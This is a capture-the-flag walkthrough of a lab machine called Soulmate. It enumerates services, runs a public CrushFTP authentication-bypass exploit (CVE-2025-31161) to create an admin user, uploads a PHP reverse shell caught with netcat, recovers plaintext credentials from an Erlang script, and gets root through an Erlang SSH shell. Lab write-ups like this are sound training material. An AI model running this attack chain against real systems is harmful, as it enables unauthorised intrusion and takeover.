# SOULMATE

First of all, let's add the hostname to the /etc/hosts file

![echo "10.10.11.86 soulmate.htb" | sudo tee -a /etc/hosts](./immagini/1-hostname.png)

Scanning the target with nmap, we find port 22 with SSH and port 80 with HTTP

![nmap -sVC soulmate.htb](./immagini/2-nmap.png)

On port 80 there is a site where we can sign up and edit our own data, but nothing interesting

![http://soulmate.htb](./immagini/3-sito.png)

Enumerating the subdomains we find ftp.soulamte.htb; let's add it to the line already created in /etc/hosts. For the enumeration we need to use the --append-domain option, since the web server only accepts requests with the fully qualified domain name (FQDN)

![gobuster vhost --append-domain -u http://soulmate.htb -w /usr/share/wordlist/Seclist-master/Discovery/DNS/subdomains-top1million-5000.txt](./immagini/4-sottodominio.png)

We go to the site and find the CrushFTP application, a data transfer server where users can also be managed directly from the web interface. In the HTML code we notice a version written several times: 11.W.657

![http://ftp.soulmate.htb](./immagini/5-sito_ftp.png)

We look for vulnerabilities with searchsploit and find an Authentication Bypass written in Python. It abuses a race condition in the authentication method to create an admin user (CVE-2025-31161)

![searchsploit crushftp](./immagini/6-searchsploit.png)

We copy it into one of our folders and run it against the CrushFTP application; after a few tries we manage to create our own user

![python3 52295.py --port 80 --target ftp.soulmate.htb --exploit --new-user <username> --password <password>](./immagini/7-exploit.png)

We manage to log in and, going to the admin page and then to user manager, the user ben can see the site's folder (webProd); we copy it and add it to our user, then save

![login with the created user](./immagini/8.0-crushftp1.png)\
![files of user ben](./immagini/8.1-crushftp2.png)\
![files of the created user](./immagini/8.2crushftp3.png)

Now we can create a php reverse shell and upload it into the webProd folder

![https://www.revshells.com/](./immagini/9.0-rev_shell.png)\
![upload file](./immagini/9.1-upload_shell.png)

We open the port with netcat on our machine and browse to the reverse shell in the browser: we get a shell as www-data

![nc -lnvp <porta>](./immagini/10.png)

We look at the open sockets and notice that on port 2222 there is an SSH server written in Erlang

![ss -lntp - nc 127.0.0.1 2222](./immagini/11-socket.png)

We look for the Erlang directories to see if there is anything useful written in them

![find / type d -name erlang 2>/dev/null](./immagini/12-erlang_dir.png)

We find the credentials of the user ben inside the file /usr/local/lib/erlang_login/start.escript

![ben:HouseH0ldings998](./immagini/13-ben_cred.png)

We connect to the target with SSH and ben's credentials and get the flag

![/home/ben/user.txt](./immagini/14-ben_flag.png)

We connect to the Erlang service on port 2222 with ben's credentials and get an Erlang shell as root

![ssh ben@127.0.0.1 -p 2222](./immagini/15-erlang_shell.png)

For the Erlang commands I refer you to the official site: https://www.erlang.org/docs/21/man/os#cmd-1

Now we can grab the root flag

![os:cmd("ls /root/root.txt")](./immagini/16-root_flag.png)
